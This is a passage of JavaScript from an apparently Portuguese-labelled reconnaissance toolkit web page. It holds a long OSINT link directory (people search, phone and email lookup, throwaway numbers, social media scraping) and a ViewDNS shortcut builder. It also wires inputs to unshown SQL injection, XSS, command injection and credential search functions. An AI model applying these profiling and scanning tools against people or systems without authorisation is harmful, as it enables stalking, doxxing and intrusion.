  for (let i = chars.length - 1; i > 0; i--) { const j = rnd(i + 1);[chars[i], chars[j]] = [chars[j], chars[i]]; }
  const pw = chars.slice(0, len).join("");
  out.innerHTML = `<pre class="raw copyable" onclick='copy(${JSON.stringify(pw)})'>${escapeHtml(pw)}</pre>`;
}

// ============================================================ Diretório OSINT (links para sites de terceiros)
const OSINT_LINKS = [{"cat":"THROWAWAY CONTACT","items":[["Onlinesim.net","https://onlinesim.net/"],["DoNotPay","https://donotpay.com/learn/temporary-phone-number/"],["VoIP Guide: VoIPSuite","https://inteltechniques.com/voip.suite.html"],["Twilio CLI Guide","https://inteltechniques.com/voip.twilio.cli.html"],["10minutemail.com","https://10minutemail.com/"],["AnonAddy","https://anonaddy.com/"],["SimpleLogin","https://simplelogin.io/"],["MailDrop","https://maildrop.cc/"],["Send text free","https://globfone.com/send-text/"],["SendaText","https://www.sendatext.co/"],["Free Fax","https://faxzero.com/"],["Receive SMS Online","https://hs3x.com/"],["Receive SMS Online for FREE","http://freesmsverification.com/"],["Smstome.com","https://smstome.com/"],["Amazon SNS","https://aws.amazon.com/sns/"],["Twilio","https://www.twilio.com/"],["One-time Mobile by @OsintStash","https://threader.app/thread/1199785692274077696"]]},{"cat":"UNIFIED SEARCH","items":[["IntelTechniques OSINT","https://inteltechniques.com/tools/"],["SynapsInt","https://synapsint.com/"],["InfoTracer","https://infotracer.com/"],["MetaDefender","https://metadefender.opswat.com/"],["Username Search","https://usersearch.org/"],["SpyTox","https://www.spytox.com/"],["Effect Group","https://effectgroup.io/"],["osrframework","https://pypi.org/project/osrframework/"],["Google Custom Search","https://cse.google.com/cse?cx=017648920863780530960:lddgpbzqgoi"],["OSINT Search Engine","https://cse.google.com/cse/publicurl?cx=006290531980334157382:qcaf4enph7i"],["LinkScope","https://github.com/AccentuSoft/LinkScope_Client"],["IOA","https://www.io-archive.org/"],["Criminal IP","https://www.criminalip.io/"]]},{"cat":"PEOPLE","items":[["IDCrawl","https://www.idcrawl.com/"],["WebMii","https://webmii.com/"],["Tools","https://intelx.io/tools?tab=person"],["TruePeopleSearch","https://www.truepeoplesearch.com/"],["Free People Search","https://www.peoplefinder.com/"],["fastpeoplesearch","https://fastpeoplesearch.com/"],["Yandex People Search","https://yandex.ru/people"],["FamilyTree","https://www.familytreenow.com/"],["People Search","http://itools.com/search/people-search"],["People Search Engine","https://cse.google.com/cse?cx=14db36e158cd791c0"],["Dating Sites Search Engine","https://cse.google.com/cse?cx=c7b340447e1e12653"],["192","https://www.192.com/"],["International","https://www.infobel.com/"],["People search Tool","https://www.aware-online.com/en/osint-tools/people-search-tool/"],["PeekYou","https://www.peekyou.com/"],["White Pages","https://www.whitepages.com/"],["New Canada 411","https://www.canada411.ca/"],["411","http://411.com/"],["TruthFinder","https://www.truthfinder.com/"],["zaba search","https://www.zabasearch.com/"],["Thats them","https://thatsthem.com/"],["People search","https://radaris.com/"],["No.1 Free People Search","http://www.yasni.com/"],["Gofindwho.com","https://gofindwho.com/"],["xlek","https://xlek.com/"],["Ufind.name","https://ufind.name/"]]},{"cat":"USERNAME","items":[["WhatsMyName Web","https://whatsmyname.app/"],["Username Checker","https://analyzeid.com/username/"],["Username Search","https://www.idcrawl.com/username"],["Tools","https://intelx.io/tools?tab=username"],["maigret","https://pypi.org/project/maigret/"],["sherlock","https://github.com/sherlock-project/sherlock"],["socialscan","https://pypi.org/project/socialscan/"],["socid-extractor","https://pypi.org/project/socid-extractor/"],["social-analyzer","https://pypi.org/project/social-analyzer/"],["KnowEm","https://knowem.com/"],["Check Usernames","https://checkusernames.com/"],["Username Checker (checkuser.org)","https://checkuser.org/"],["Namechk","https://namechk.com/"],["Lullar Com","https://com.lullar.com/"],["SearchPOF.com","https://searchpof.com/"],["OSINT Toolkit","https://one-plus.github.io/EmailUsername"],["Username search tool","https://www.aware-online.com/en/osint-tools/username-search-tool/"],["snoop","https://github.com/snooppr/snoop"],["quidam","https://pypi.org/project/quidam/"]]},{"cat":"EMAIL","items":[["Identificator.space","https://identificator.space/"],["Epieos Email Lookup","https://epieos.com/"],["Intelligence X","https://intelx.io/tools?tab=email"],["holehe","https://pypi.org/project/holehe/"],["Infoga","http://github.com/m4ll0k/Infoga"],["email2phonenumber","https://github.com/martinvigo/email2phonenumber"],["Trumail","https://trumail.io/"],["Email Verifier","https://hunter.io/email-verifier"],["Verify Email","https://verify-email.org/"],["Reverse Whois (osint.sh)","https://osint.sh/reversewhois/"],["Email Dossier","https://centralops.net/co/emaildossier.aspx"],["Email Format","https://www.email-format.com/"],["Email Header Analyzer (MxToolbox)","https://mxtoolbox.com/EmailHeaders.aspx"],["E-mail search tool","https://www.aware-online.com/osint-tools/e-mail-search-tool/"],["Proofy","https://proofy.io/"],["Email Permutator","http://metricsparrow.com/toolkit/email-permutator/"],["Phonebook.cz","https://phonebook.cz/"],["Email Breach Analysis","https://www.hotsheet.com/inoitsu/"],["Emailrep.io","https://emailrep.io/"],["Email Finder (osint.sh)","https://osint.sh/email/"],["EmailHarvester","https://pypi.org/project/EmailHarvester/"],["h8mail","https://pypi.org/project/h8mail/"],["WhatBreach","https://github.com/Ekultek/WhatBreach"],["buster","https://github.com/sham00n/buster"],["Anymailfinder.com","https://anymailfinder.com/"],["ProtOSINT","https://github.com/pixelbubble/ProtOSINT"]]},{"cat":"PHONE","items":[["IntelTechniques Telephone","https://inteltechniques.com/tools/Telephone.html"],["PhoneInfoga (demo)","https://demo.phoneinfoga.crvx.fr/"],["Reverse Phone Lookup (idcrawl)","https://www.idcrawl.com/phone"],["ignorant","https://pypi.org/project/ignorant/"],["PhoneInfoga (GitHub)","https://github.com/sundowndev/PhoneInfoga"],["Moriarty-Project","https://github.com/AzizKpln/Moriarty-Project"],["collector","https://github.com/galihap76/collector"],["Truecaller Search Engine","https://cse.google.com/cse?cx=c46b76bce1848d976"],["Nuwber","https://nuwber.com/"],["Who Called Me","https://www.whocalledme.com/"],["Phone number search Tool","https://www.aware-online.com/en/osint-tools/phone-number-search-tool/"],["Validnumber.com","https://validnumber.com/"],["Reverse Phone Lookup (zlookup)","https://www.zlookup.com/"],["Reverse Phone Lookup (reversephonecheck)","https://www.reversephonecheck.com/"],["Truecaller","https://www.truecaller.com/"],["Phone Number Lookup Tool","https://shadowcrypt.net/tools/phone"],["SYNC.me","https://sync.me/"],["OpenCelliD","https://opencellid.org/"],["CellTower Locator","http://www.cell2gps.com/"],["Find GSM base stations cell id coordinates","https://cellidfinder.com/"],["Phone Scoop","https://www.phonescoop.com/phones/"],["GSM Arena","https://www.gsmarena.com/"],["Fcc.io","http://fcc.io/"],["Oldphonebook.com","http://www.oldphonebook.com/"],["carrier lookup","https://www.carrierlookup.com/"],["Free Reverse Phone Lookup","https://spydialer.com/default.aspx"],["Phonerator","https://www.martinvigo.com/tools/phonerator/"]]},{"cat":"SOCIAL MEDIA","items":[["Hunt Intelligence","https://www.huntintel.io/"],["snscrape","https://pypi.org/project/snscrape/"],["Social Profiles Finder","https://www.social-searcher.com/search-users/"],["Who posted what?","https://whopostedwhat.com/"],["VK Search Engine","https://cse.google.com/cse?cx=f5e7cd4c6e33954ec"],["Skype Search Engine","https://www.skypli.com/"],["Vimeo search tool","https://www.aware-online.com/en/osint-tools/vimeo-search-tool/"],["Kribrum.io","https://kribrum.io/"],["Graphtreon.com","https://graphtreon.com/"],["Social Search Engine","https://www.socialsearchengine.org/"],["Instagram, Reddit & Snapchat","https://one-plus.github.io/Instagram"],["Google to search profiles on Dribbble","https://recruitin.net/dribbble.php"],["Google to search profiles on Xing","https://recruitin.net/xing.php"],["OSINT & SOCMINT Tooling","https://osint.support/chrome-extensions/2019/09/29/osint-socmint-tooling.html"]]},{"cat":"FACEBOOK","items":[["IntelTechniques Facebook","https://inteltechniques.com/tools/Facebook.html"],["Facebook Search Engine","https://cse.google.com/cse?cx=95ae46262a5f2958e"],["Facebook Photo Search Engine","https://cse.google.com/cse/publicurl?cx=013991603413798772546:jyvyp2ppxma"],["Facebook Search (sowsearch)","https://www.sowsearch.info/"],["Facebook Search (social-searcher)","https://www.social-searcher.com/facebook-search/"],["Facebook Video Downloader","https://fbdown.github.io/"],["Facebook Search Tool","https://www.aware-online.com/osint-tools/facebook-search-tool/"],["Find My Facebook ID","https://commentpicker.com/find-facebook-id.php"],["Facebook Geo","https://www.osintcombine.com/facebook-geo-pages"],["Facebook Friends List Generator","https://osint.support/chrome-extensions/2019/10/20/facebook-friends-list-generator.html"],["Facebook Entity Id Parser","https://osint.support/chrome-extensions/2019/09/08/facebook-entity-id-parser.html"],["Facebook Profile Id Grabber","https://osint.support/chrome-extensions/2019/09/01/facebook-profile-id-grabber.html"],["Facebook Email Reverse Lookup","https://osint.support/chrome-extensions/2019/09/01/facebook-email-reverse-lookup.html"],["Facebook Profile Directory","https://www.facebook.com/directory/"],["Have I Been Zucked?","https://haveibeenzucked.com/"]]},{"cat":"TWITTER","items":[["IntelTechniques Twitter","https://inteltechniques.com/tools/Twitter.html"],["Nitter.hu","https://nitter.hu/"],["Nitter.it","https://nitter.it/"],["BirdHunt","https://birdhunt.co/"],["Nitter Instances","https://xnaas.github.io/nitter-instances/"],["twint","https://pypi.org/project/twint/"],["Twitter Search Engine","https://cse.google.com/cse?cx=5857bab69c8b8e37e"],["Tweet Finder","https://cse.google.com/cse/publicurl?cx=016621447308871563343:u4r_fupvs-e"],["Twitter Photo Search","https://cse.google.com/cse/publicurl?cx=006290531980334157382:_ltcjq0robu"],["Tweet Archive Search","https://cse.google.com/cse/publicurl?cx=005797772976587943970:kffjgylvzwu"],["Twitter Advanced Search","https://twitter.com/search-advanced"],["Twitter / Profiles Directory","https://twitter.com/i/directory/"],["TweetBeaver","https://tweetbeaver.com/"],["Twitter search tool","https://www.aware-online.com/en/osint-tools/twitter-search-tool/"],["Google to search profiles on Twitter","https://recruitin.net/twitter.php"],["Tweettioc.com","http://tweettioc.com/"],["Search Twitter Bios and Profiles","https://followerwonk.com/bio"],["The one million tweet map","https://onemilliontweetmap.com/"],["Tweet Binder","https://www.tweetbinder.com/"],["Twitter Search (one-plus)","https://one-plus.github.io/Twitter"],["Twitter Monitoring","https://one-plus.github.io/TwitterMonitor"],["Thread Reader","https://threadreaderapp.com/"],["Search Twitter Users","https://pushshift.io/twitter-user-search/"],["Getdewey.co","https://getdewey.co/"],["geosocial footprint","http://geosocialfootprint.com/"],["tweetmap","https://www.omnisci.com/demos/tweetmap"],["DoesFollow","https://doesfollow.com/"],["Sleeping Time","http://sleepingtime.org/"],["Twitter Analytics","https://foller.me/"],["Tweet Topic Explorer","http://tweettopicexplorer.neoformix.com/"],["TruthNest","https://app.truthnest.com/"],["getdaytrends","https://getdaytrends.com/"],["Twitter Trending Hashtags and Topics","https://www.trendsmap.com/"],["Socialbearing","https://socialbearing.com/"],["Twiangulate","http://twiangulate.com/search/"],["First Tweet","http://ctrlq.org/first/"],["Twittertrails.com","http://twittertrails.com/"],["Download Twitter Followers into Excel","https://www.vicinitas.io/free-tools/download-twitter-followers"]]},{"cat":"SEARCH ENGINES","items":[["IntelTechniques Search Engine","https://inteltechniques.com/tools/Search.html"],["Google Advanced Search","https://www.google.com/advanced_search"],["Searx","https://searx.info/"],["Bing","https://www.bing.com/"],["Yandex","https://yandex.com/"],["MetaGer","https://metager3.de/en/"],["Duck Duck Go","https://duckduckgo.com/"],["Search Engines Index","https://www.searchenginesindex.com/"],["carrot2","https://search.carrot2.org/#/search/web"],["Qwant","https://www.qwant.com/"],["Startpage","https://startpage.com/"],["Mailing List Search","https://cse.google.com/cse/publicurl?cx=013991603413798772546:sipriovnbxq"],["swisscows","https://swisscows.com/"],["Crossref","https://search.crossref.org/"],["Brave Search","https://search.brave.com/"],["Mojeek","https://www.mojeek.com/"],["Yahoo Search","https://search.yahoo.com/"],["Baidu","https://www.baidu.com/"],["Ecosia","https://www.ecosia.org/"],["Dogpile","https://www.dogpile.com/"],["Zoo Search","https://www.metacrawler.com/"],["App Store and iTunes search engine","https://fnd.io/"],["Ask","https://www.search.ask.com/"],["ZorexEye","http://zorexeye.com/"],["Yassen.com","http://yassen.com/"],["Flippity","https://www.flippity.com/"],["keys.openpgp.org","https://keys.openpgp.org/"],["MIT PGP Key Server","https://pgp.mit.edu/"],["Ipse.io","https://www.ipse.io/"],["Ipfs-search.com","https://ipfs-search.com/#/search"],["Debate.cards","http://debate.cards/"],["Argumentsearch.com","http://argumentsearch.com/"],["Meganzsearch.com","https://www.meganzsearch.com/"],["Engine.presearch.org","https://engine.presearch.org/"],["Blockscan.com","https://blockscan.com/"],["Publc.com","https://publc.com/"],["GoPit Search Engine","https://www.gopit.com/socialsearch/index.php?type=Social"],["Document search engine (doc-txt)","http://www.doc-txt.com/"],["CachedViews.com","https://cachedviews.com/"],["MAC Address Lookup (maclookup.app)","https://maclookup.app/"],["sploitus","https://sploitus.com/"],["Vulmon","https://vulmon.com/"],["Vulnerability & Exploit Database (Rapid7)","https://www.rapid7.com/db/"],["Google & Bing (one-plus)","https://one-plus.github.io/GoogleBing"],["Bookmarks (one-plus)","https://one-plus.github.io/Bookmarks"],["Boardreader - Forum Search","https://boardreader.com/"],["Libgen.rs","http://libgen.rs/"],["Stacksearch","https://stacksear.ch/"],["SearchTempest","https://www.searchtempest.com/"],["2lingual","https://2lingual.com/"],["SEQE","https://seqe.me/"],["Milled","https://milled.com/search"],["btdig","https://btdig.com/"],["Osint Open Source Projects","https://awesomeopensource.com/projects/osint"],["Monster Crawler Search","http://monstercrawler.com/"],["Arabo.com","http://arabo.com/"],["Google Scholar","https://scholar.google.com/"],["Million Short","https://millionshort.com/"],["BeVigil","https://bevigil.com/"],["WordPress.com Search","https://en.search.wordpress.com/"],["Octosearch","https://octosearch.dootech.com/"],["Search craigslist","http://searchcraigslist.org/"],["Public AWS S3 & Azure Search","https://buckets.grayhatwarfare.com/"],["Public Buckets (osint.sh)","https://osint.sh/buckets/"],["URL Shorteners Search","https://shorteners.grayhatwarfare.com/"],["Mywoodle.com","https://mywoodle.com/"],["Search Atlas","https://searchatlas.org/"],["Google to search profiles on Stack Overflow","https://recruitin.net/stackoverflow.php"],["Binparcel.com","https://binparcel.com/"]]},{"cat":"GOOGLE CSE","items":[["Homepage Search Engine","https://cse.google.com/cse?cx=005797772976587943970:3tu7im1-rdg#gsc.tab=0"],["Amazon Cloud Search Engine","https://cse.google.com/cse?cx=005797772976587943970:g-6ohngosio#gsc.tab=0"],["Google CSE instances Search Engine","https://cse.google.com/cse?cx=009462381166450434430:vggeu3dhhgg#gsc.tab=0"],["Robots.txt Search Engine","https://cse.google.com/cse?cx=013991603413798772546:zu7epjqvunu"],["Short URL Search Engine","https://cse.google.com/cse?cx=017261104271573007538:magh-vr6t6g#gsc.tab=0"],["Wikispaces Search Engine","https://cse.google.com/cse/publicurl?cx=005797772976587943970:afbre9pr2ly"],["Dog Bites Search Engine","https://cse.google.com/cse?cx=partner-pub-8216357153102971:3267723418"],["Google Domain Hacker","https://cse.google.com/cse/publicurl?cx=005797772976587943970:ca2hiy6hmri"],["Google Drive Folder Search Engine","https://cse.google.com/cse/publicurl?cx=013991603413798772546:nwzqlcysx_w"],["Chrome Extension Archive Search Engine","https://cse.google.com/cse/publicurl?cx=000501358716561852263:h-5uyshsclq"],["Github with Awesome-List Search Engine","https://cse.google.com/cse/publicurl?cx=017261104271573007538:fqn_jyftcdq"],["Better Chrome Web Store Search Engine","https://cse.google.com/cse/publicurl?cx=006205189065513216365:pn3lumi80ne"],["App Store Custom Search Engine","https://cse.google.com/cse/publicurl?cx=006205189065513216365:aqogom-kfne"],["*.Google.com Hack Attack","https://cse.google.com/cse/publicurl?cx=017648920863780530960:lddgpbzqgoi"],["Search by FileType","https://cse.google.com/cse/publicurl?cx=013991603413798772546:mu-oio3a980"],["Search Engine Finder","https://cse.google.com/cse?cx=016621447308871563343:nyvaorurd5l"],["Mindmap Search Engine","http://cse.google.com/cse?cx=013991603413798772546:gj6rx9spox8#gsc.tab=0"],["Slack/Discord/Zoom Invites Search","https://cse.google.com/cse?cx=8e26eca532ec2cba3"],["Cloud Bucket Search Engine","https://cse.google.com/cse?cx=d80f8518b11b1438e"]]},{"cat":"MAPS","items":[["Google Maps","https://www.google.com/maps"],["Bing Maps","https://www.bing.com/maps"],["Yandex.Maps","https://yandex.com/maps/"],["Generate a panorama","https://www.udeuschle.de/panoramas/makepanoramas_en.htm"],["Mapillary","https://www.mapillary.com/app/"],["Geonarra.com","https://www.geonarra.com/"],["Waze","https://www.waze.com/live-map"],["Baidu Maps","https://map.baidu.com/"],["DigitalGlobe","https://discover.digitalglobe.com/"],["MapQuest","https://www.mapquest.com/"],["OpenStreetMap","https://www.openstreetmap.org/"],["Maps.descarteslabs.com","https://maps.descarteslabs.com/"],["ArcGIS Wildfire Map","https://www.arcgis.com/home/webmap/viewer.html?webmap=df8bcc10430f48878b01c96e907a1fc3#!"],["Living Atlas of the World (ArcGIS)","https://livingatlas.arcgis.com/en/browse/"],["FIRMS","https://firms.modaps.eosdis.nasa.gov/map/"],["COVID-19 Map","https://coronavirus.jhu.edu/map.html"],["Ukraine Interactive map","https://liveuamap.com/"],["Satellites.pro","https://satellites.pro/"],["Military bases around the world (uMap)","https://umap.openstreetmap.fr/en/map/military-bases-around-the-world_510207"],["Wikimapia","http://wikimapia.org/"],["Map of Syrian Civil War","https://syria.liveuamap.com/"],["Radio Garden","http://radio.garden/search"],["Windy","https://www.windy.com/-Webcams/webcams"],["Gpx File Editor","https://gpx.studio/"],["OALLEY","https://www.oalley.net/app/"],["KartaView","https://kartaview.org/map/"],["Google Map Search Engine","https://cse.google.com/cse?cx=013991603413798772546:mofb1uoaebi"],["Power Plants in the United States","https://www.arcgis.com/apps/dashboards/201fc98c0d74482d8b3acb0c4cc47f16"],["UK Onshore Oil and Gas Activity","https://www.arcgis.com/apps/webappviewer/index.html?id=29c31fa4b00248418e545d222e57ddaa"],["MODIS Wildfire","https://www.arcgis.com/apps/dashboards/bf5df3a49a624521844a2e5e1ec7df05"],["Earthquake Watch","https://www.arcgis.com/apps/dashboards/c8af9c5411814584b460cc87cb7c3780"],["InciWeb","https://inciweb.nwcg.gov/"],["Earth (nullschool)","https://earth.nullschool.net/#current"],["Live-action-map.com","https://www.live-action-map.com/"],["awesome-maps-ukraine","https://github.com/Symbian9/awesome-maps-ukraine"],["Ukraine Live Cams","https://nagix.github.io/ukraine-livecams"],["Ukraine War Map/Heatmap","https://ruarq.github.io/ukraine-war-heatmap"],["Live map of London Underground trains","https://traintimes.org.uk/map/tube/"],["Livecorona.co.kr","https://livecorona.co.kr/"],["TfL JamCams","https://www.tfljamcams.net/"],["Cesium Stories","https://cesium.com/ion/stories/viewer/?id=8be6f99c-0d4c-46ce-91a3-313e3cac62fe"]]},{"cat":"GEO","items":[["GeoNames","https://www.geonames.org/"],["Geoseer.net","https://www.geoseer.net/"],["GeoINT Search","https://cse.google.com/cse?cx=015328649639895072395:sbv3zyxzmji#gsc.tab=0"],["GeoIP Tracker tool","https://shadowcrypt.net/tools/geoip"],["Earth Engine Dataset","https://developers.google.com/earth-engine/datasets/"],["GeoPlatform Portal","https://www.geoplatform.gov/"],["Inspire-geoportal.eu","http://www.inspire-geoportal.eu/"],["FAO Map Catalog","https://data.apps.fao.org/map/catalog/srv/eng/catalog.search#/home"],["Datacore-gn.unepgrid.ch","https://datacore-gn.unepgrid.ch/"],["ISRIC Data Hub","https://data.isric.org/geonetwork/srv/eng/catalog.search#/home"],["geocreepy","http://www.geocreepy.com/"],["US Crisis Monitor","https://acleddata.com/special-projects/us-crisis-monitor/"],["Toronto Live","https://apps.esri.ca/torontolive/"],["geoprotests API","https://rapidapi.com/gisfromscratch/api/geoprotests/"],["geoint-py","https://github.com/gisfromscratch/geoint-py"],["geoclustering","https://pypi.org/project/geoclustering/"]]}];

const VIEWDNS_TOOLS = [
  ["Reverse IP Lookup", "reverseip", "host", "&t=1"],
  ["Reverse Whois", "reversewhois", "q", ""],
  ["IP History", "iphistory", "domain", ""],
  ["DNS Report", "dnsreport", "domain", ""],
  ["Subdomain Discovery", "subdomains", "domain", ""],
  ["Reverse NS Lookup", "reversens", "ns", ""],
  ["IP Location", "iplocation", "ip", ""],
  ["Chinese Firewall Test", "chinesefirewall", "domain", ""],
  ["DNS Propagation", "propagation", "domain", ""],
  ["Is My Site Down", "ismysitedown", "domain", ""],
  ["Reverse MX Lookup", "reversemx", "mx", ""],
  ["Whois Lookup", "whois", "domain", ""],
  ["HTTP Headers", "httpheaders", "domain", ""],
  ["DNS Record Lookup", "dnsrecord", "domain", ""],
  ["Port Scanner", "portscan", "host", ""],
  ["Traceroute", "traceroute", "domain", ""],
  ["Spam DB Lookup", "spamdblookup", "ip", ""],
  ["Reverse DNS", "reversedns", "ip", ""],
  ["Iran Firewall Test", "iranfirewall", "siteurl", ""],
  ["Ping", "ping", "domain", ""],
  ["DNSSEC Check", "dnssec", "domain", ""],
  ["Abuse Contact Lookup", "abuselookup", "domain", ""],
  ["MAC Address Lookup", "maclookup", "mac", ""],
  ["Free Email Lookup", "freeemail", "domain", ""],
  ["ASN Lookup", "asnlookup", "asn", ""],
];

function runViewDns() {
  const out = document.getElementById("vd-out");
  const q = document.getElementById("vd-q").value.trim();
  if (!q) return error(out, "Informe um domínio, IP, ASN ou MAC.");
  addFinding("ViewDNS atalhos", q, { q });
  let html = `<div class="card"><h4>Atalhos prontos (abrem no navegador)</h4>`;
  for (const [label, path, param, extra] of VIEWDNS_TOOLS) {
    const url = `https://viewdns.info/${path}/?${param}=${encodeURIComponent(q)}${extra || ""}`;
    html += `<div class="kv"><a class="mini" href="${url}" target="_blank" rel="noopener">${escapeHtml(label)} &#8599;</a></div>`;
  }
  html += `</div>`;
  out.innerHTML = html;
}

function buildOsintDirectory() {
  const out = document.getElementById("osintdir-out");
  if (!out) return;
  let html = "";
  for (const cat of OSINT_LINKS) {
    html += `<div class="card osintdir-cat"><h4>${escapeHtml(cat.cat)} (${cat.items.length})</h4>`;
    for (const [name, url] of cat.items) {
      html += `<div class="kv osintdir-item" data-q="${escapeHtml((name + " " + cat.cat).toLowerCase())}"><a class="mini" href="${url}" target="_blank" rel="noopener">${escapeHtml(name)} &#8599;</a></div>`;
    }
    html += `</div>`;
  }
  out.innerHTML = html;
}
function filterOsintDirectory() {
  const q = document.getElementById("osintdir-filter").value.trim().toLowerCase();
  document.querySelectorAll(".osintdir-cat").forEach(catEl => {
    let visible = 0;
    catEl.querySelectorAll(".osintdir-item").forEach(itEl => {
      const show = !q || itEl.dataset.q.includes(q);
      itEl.style.display = show ? "" : "none";
      if (show) visible++;
    });
    catEl.style.display = visible ? "" : "none";
  });
}
buildOsintDirectory();

// Enter dispara acao principal
const enterMap = { "dork-domain": runDorks, "ps-host": runPortscan, "dns-domain": runDns, "ipinfo-ip": runIpinfo, "rdap-q": runRdap, "hd-url": runHeaders, "sub-domain": runSubdomain, "dir-url": runDirscan, "cve-q": runCve, "breach-key": runBreach, "osint-domain": runOsint, "crawl-url": runCrawl, "uh-user": runUserhunt, "rp-url": runRepeater, "cred-q": searchCreds, "sq-url": runSqli, "apk-q": runApkList, "xss-url": runXss, "ci-url": runCmdinject, "dt-domain": runDnstwist, "rv-range": runRevdns, "u-pwned-pass": runPwpwned, "revimg-url": runReverseImageLinks, "vd-q": runViewDns };
for (const [id, fn] of Object.entries(enterMap)) {
  const el = document.getElementById(id);
  if (el) el.addEventListener("keydown", e => { if (e.key === "Enter") { e.preventDefault(); fn(); } });
}
